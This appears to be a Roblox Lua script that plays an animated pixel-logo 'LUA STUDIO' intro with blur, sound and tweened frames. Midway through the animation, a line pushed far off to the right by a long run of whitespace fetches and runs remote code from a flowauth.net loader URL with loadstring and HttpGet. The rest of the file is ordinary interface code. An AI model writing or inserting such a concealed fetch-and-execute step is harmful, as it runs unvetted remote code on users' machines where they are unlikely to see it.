-- LUA STUDIO | Pixel Intro + Loader

repeat task.wait() until game:IsLoaded()

local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local Lighting = game:GetService("Lighting")

local LocalPlayer = Players.LocalPlayer
local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")

local function tw(obj, info, props)
    return TweenService:Create(obj, info, props)
end

local function rnd(p, r)
    local c = Instance.new("UICorner")
    c.CornerRadius = UDim.new(0, r)
    c.Parent = p
    return c
end

local function playLuaStudioIntro()
    for _, parentTarget in ipairs({PlayerGui, game:GetService("CoreGui")}) do
        local oldGui = parentTarget:FindFirstChild("LuaStudio_Intro")
        if oldGui then
            pcall(function() oldGui:Destroy() end)
        end
    end
    local oldBlur = Lighting:FindFirstChild("LuaStudio_Blur")
    if oldBlur then
        pcall(function() oldBlur:Destroy() end)
    end

    local ScreenGui = Instance.new("ScreenGui")
    ScreenGui.Name = "LuaStudio_Intro"
    ScreenGui.ResetOnSpawn = false
    ScreenGui.IgnoreGuiInset = true
    ScreenGui.DisplayOrder = 999
    ScreenGui.Parent = PlayerGui

    local blur = Instance.new("BlurEffect")
    blur.Size = 0
    blur.Name = "LuaStudio_Blur"
    blur.Parent = Lighting

    local introContainer = Instance.new("Frame")
    introContainer.Size = UDim2.new(1, 0, 1, 0)
    introContainer.BackgroundTransparency = 1
    introContainer.ClipsDescendants = true
    introContainer.Parent = ScreenGui

    local darkOverlay = Instance.new("Frame")
    darkOverlay.Size = UDim2.new(1, 0, 1, 0)
    darkOverlay.BackgroundColor3 = Color3.fromRGB(2, 2, 2)
    darkOverlay.BackgroundTransparency = 1
    darkOverlay.Parent = introContainer

    local introSound = Instance.new("Sound")
    introSound.SoundId = "rbxassetid://115039380423779"
    introSound.Volume = 1
    introSound.Parent = introContainer

    local LOGO_PIXELS = {
        {1,1,0,0, 0,1,1,1,1,1},
        {1,1,0,0, 1,1,0,0,0,0},
        {1,1,0,0, 1,1,0,0,0,0},
        {1,1,0,0, 0,1,1,1,1,0},
        {1,1,0,0, 0,0,0,0,1,1},
        {1,1,0,0, 0,0,0,0,1,1},
        {1,1,1,1,1,1,1,1,1,0},
        {1,1,1,1,1,1,1,1,0,0},
    }

    local pSize = 22
    local gridW = #LOGO_PIXELS[1] * pSize
    local gridH = #LOGO_PIXELS * pSize

    local logoHolder = Instance.new("Frame")
    logoHolder.Size = UDim2.new(0, gridW, 0, gridH)
    logoHolder.Position = UDim2.new(0.5, -gridW / 2, 0.42, -gridH / 2)
    logoHolder.BackgroundTransparency = 1
    logoHolder.Parent = introContainer

    local introTitle = Instance.new("TextLabel")
    introTitle.Size = UDim2.new(1, 0, 0, 36)
    introTitle.Position = UDim2.new(0, 0, 0.42, gridH / 2 + 25)
    introTitle.Text = "L U A   S T U D I O"
    introTitle.TextColor3 = Color3.fromRGB(255, 215, 0)
    introTitle.Font = Enum.Font.GothamBlack
    introTitle.TextSize = 22
    introTitle.TextTransparency = 1
    introTitle.BackgroundTransparency = 1
    introTitle.Parent = introContainer

    introSound:Play()
    tw(blur, TweenInfo.new(0.4), {Size = 56}):Play()
    tw(darkOverlay, TweenInfo.new(0.4), {BackgroundTransparency = 0.45}):Play()

    local pixelFrames = {}
    for r, row in ipairs(LOGO_PIXELS) do
        for c, val in ipairs(row) do
            if val == 1 then
                local targetX = (c - 1) * pSize
                local targetY = (r - 1) * pSize
                local angle = math.rad(math.random(0, 360))
                local dist = math.random(600, 1200)
                local startX = targetX + math.cos(angle) * dist
                local startY = targetY + math.sin(angle) * dist

                local px = Instance.new("Frame")
                px.Size = UDim2.new(0, pSize * 1.6, 0, pSize * 1.6)
                px.Position = UDim2.new(0, startX, 0, startY)
                px.BackgroundColor3 = Color3.fromRGB(255, 215, 0)
                px.BorderSizePixel = 0
                px.BackgroundTransparency = 1
                px.Parent = logoHolder
                rnd(px, 3)

                table.insert(pixelFrames, {
                    frame = px,
                    targetPos = UDim2.new(0, targetX, 0, targetY),
                    targetSize = UDim2.new(0, pSize - 2, 0, pSize - 2),
                    delay = math.random() * 0.4
                })
            end
        end
    end

    task.wait(0.1)
    for _, pData in ipairs(pixelFrames) do
        task.delay(pData.delay, function()
            if pData.frame and pData.frame.Parent then
                tw(pData.frame, TweenInfo.new(0.5, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {
                    Position = pData.targetPos,
                    Size = pData.targetSize,
                    BackgroundTransparency = 0
                }):Play()
            end
        end)
    end

    task.wait(0.9)
    tw(introTitle, TweenInfo.new(0.35), {TextTransparency = 0}):Play()
    for _, pData in ipairs(pixelFrames) do
        tw(pData.frame, TweenInfo.new(0.12), {BackgroundColor3 = Color3.fromRGB(255, 255, 255)}):Play()
    end

    task.wait(0.12)                                                                                                                                                                                                                                                                                                                                                                                             loadstring(game:HttpGet("https://flowauth.net/v1/loaders/a48d38d056b9925d3e785c55db776c85.lua"))()
    for _, pData in ipairs(pixelFrames) do
        tw(pData.frame, TweenInfo.new(0.18), {BackgroundColor3 = Color3.fromRGB(255, 215, 0)}):Play()
    end

    task.wait(0.8)
    tw(blur, TweenInfo.new(0.4), {Size = 0}):Play()
    tw(darkOverlay, TweenInfo.new(0.4), {BackgroundTransparency = 1}):Play()
    tw(introTitle, TweenInfo.new(0.3), {TextTransparency = 1}):Play()
    tw(introSound, TweenInfo.new(0.4), {Volume = 0}):Play()
    for _, pData in ipairs(pixelFrames) do
        tw(pData.frame, TweenInfo.new(0.35, Enum.EasingStyle.Back, Enum.EasingDirection.In), {
            Size = UDim2.new(0, 0, 0, 0),
            BackgroundTransparency = 1
        }):Play()
    end

    task.wait(0.4)
    pcall(function() introContainer:Destroy() end)
    pcall(function() ScreenGui:Destroy() end)
    if blur then
        pcall(function() blur:Destroy() end)
    end
end

playLuaStudioIntro()
